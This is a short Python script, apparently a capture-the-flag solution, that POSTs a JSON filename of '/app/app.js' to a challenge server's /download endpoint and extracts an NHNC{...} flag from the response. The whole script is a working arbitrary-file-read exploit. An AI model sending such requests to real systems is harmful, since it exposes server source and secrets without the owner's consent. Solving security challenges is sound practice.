#!/usr/bin/env python3
import re
import subprocess
import sys

BASE = "https://c2-www-web-where.whale-tw.com"


def main():
    body = '{"filename":"/app/app.js"}'
    cmd = [
        "curl",
        "-skS",
        "--http1.1",
        "-m",
        "10",
        "-X",
        "POST",
        "-H",
        "Content-Type: application/json",
        "--data-binary",
        body,
        BASE + "/download",
    ]
    p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    sys.stderr.write(p.stderr.decode("utf-8", "replace"))
    text = p.stdout.decode("utf-8", "replace")
    m = re.search(r"NHNC\{[^}\r\n]+\}", text)
    if not m:
        print(text[:1000])
        raise SystemExit(1)
    print(m.group(0))


if __name__ == "__main__":
    main()
